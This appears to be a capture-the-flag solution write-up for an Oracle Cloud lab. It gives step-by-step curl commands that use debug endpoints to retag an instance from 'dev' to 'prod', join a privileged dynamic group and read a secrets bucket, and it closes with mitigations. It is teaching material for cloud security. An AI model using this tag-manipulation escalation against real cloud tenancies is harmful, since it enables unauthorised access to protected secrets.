# Solution: Tag Manipulation → Dynamic Group Privilege Escalation

## Overview

The Zoo Animal Registry app has debug endpoints that expose OCI API access through the instance principal. The instance is tagged `Iguana.Environment = dev` (low privilege) but has permission to update its own tags. By changing the tag to `prod`, the instance joins the prod dynamic group which has read access to the secrets bucket.

## Step-by-Step Walkthrough

### 1. Discover the application

Browse to the app. It's a simple animal registry for zoo staff. Nothing exploitable in the main functionality.

```bash
curl http://localhost:8080/api/animals
```

### 2. Find the debug endpoints

Probe for common debug/admin paths:

```bash
# Instance metadata
curl http://localhost:8080/api/debug/instance

# Current tags
curl http://localhost:8080/api/debug/tags
```

The `/api/debug/tags` response reveals:
```json
{
  "instance_id": "ocid1.instance.oc1.eu-frankfurt-1.xxxx",
  "display_name": "ociguana-tag-privesc-app",
  "defined_tags": {
    "Iguana": {
      "Environment": "dev"
    }
  },
  "lifecycle_state": "RUNNING"
}
```

Key observation: the instance is tagged `Iguana.Environment = dev`.

### 3. Confirm current access level

Try reading from both buckets (get the namespace from instance metadata or terraform outputs):

```bash
# Dev bucket - should work
curl -X POST http://localhost:8080/api/debug/read-bucket \
  -H "Content-Type: application/json" \
  -d '{"namespace":"<NAMESPACE>","bucket":"ociguana-tag-privesc-dev-data","object":"readme.txt"}'

# Prod bucket - should fail with 404/403
curl -X POST http://localhost:8080/api/debug/read-bucket \
  -H "Content-Type: application/json" \
  -d '{"namespace":"<NAMESPACE>","bucket":"ociguana-tag-privesc-prod-secrets","object":"flag.txt"}'
```

The dev bucket returns the readme. The prod bucket returns an authorization error - the dev dynamic group doesn't have access.

### 4. Change the tag (the privilege escalation)

The debug endpoint lets us update the instance's defined tags:

```bash
curl -X POST http://localhost:8080/api/debug/update-tag \
  -H "Content-Type: application/json" \
  -d '{"namespace":"Iguana","key":"Environment","value":"prod"}'
```

Response:
```json
{
  "status": "success",
  "message": "Tag Iguana.Environment updated to 'prod'",
  "defined_tags": {
    "Iguana": {
      "Environment": "prod"
    }
  }
}
```

### 5. Wait for dynamic group propagation

OCI dynamic group membership based on tags can take a few minutes to propagate. The instance principal token also has a cache TTL. Wait 2-5 minutes, then verify:

```bash
# Confirm the tag change stuck
curl http://localhost:8080/api/debug/tags
```

### 6. Read the flag

Now the instance is in the prod dynamic group:

```bash
curl -X POST http://localhost:8080/api/debug/read-bucket \
  -H "Content-Type: application/json" \
  -d '{"namespace":"<NAMESPACE>","bucket":"ociguana-tag-privesc-prod-secrets","object":"flag.txt"}'
```

Response:
```json
{
  "bucket": "ociguana-tag-privesc-prod-secrets",
  "object": "flag.txt",
  "content": "FLAG{oci_tag_manipulation_dynamic_group_privesc}"
}
```

## Why This Works

1. **Dynamic groups match on tags**: The prod dynamic group rule is `tag.Iguana.Environment.value = 'prod'`. Changing the tag value is sufficient to join the group.

2. **`use instances` allows tag updates**: The dev policy grants `use instances` in the compartment. In OCI, `use` on instances includes the `UpdateInstance` API operation, which can modify defined tags.

3. **`use tag-namespaces` allows applying tags**: To apply a defined tag, the caller also needs `use tag-namespaces` in the compartment where the tag namespace lives. The dev policy grants this.

4. **Policies are additive**: Once the instance joins the prod dynamic group, it gains the prod policy's permissions. The old dev permissions may no longer apply (since the tag no longer matches `dev`), but the attacker already has what they need.

## Mitigation

- **Never grant `use instances` to dynamic groups** unless absolutely necessary. If the instance needs to read its own metadata, use IMDS - don't give it Compute API access.
- **Use instance OCID matching** instead of tag matching for dynamic groups that gate access to sensitive resources.
- **Restrict tag namespace permissions**: Use `inspect tag-namespaces` instead of `use tag-namespaces` if the instance only needs to read tags.
- **Monitor tag changes**: Set up OCI Audit log alerts for `UpdateInstance` calls that modify defined tags.
- **Separate tag namespaces for security boundaries**: Don't use the same tag namespace for both organizational labeling and IAM-relevant dynamic group matching.

## Comparison with Other Providers

| Concept | OCI | Other Providers |
|---|---|---|
| Instance identity | Dynamic group (tag/compartment-based matching) | IAM role attached at launch |
| Change identity | Change a tag (requires compute + tag perms) | Must detach/attach role (requires IAM perms) |
| Tag-based access | Dynamic group matching rules | Resource policies + tag conditions |
| Self-mutation risk | Instance CAN change its own tags → group membership | Instance can't change its own role |
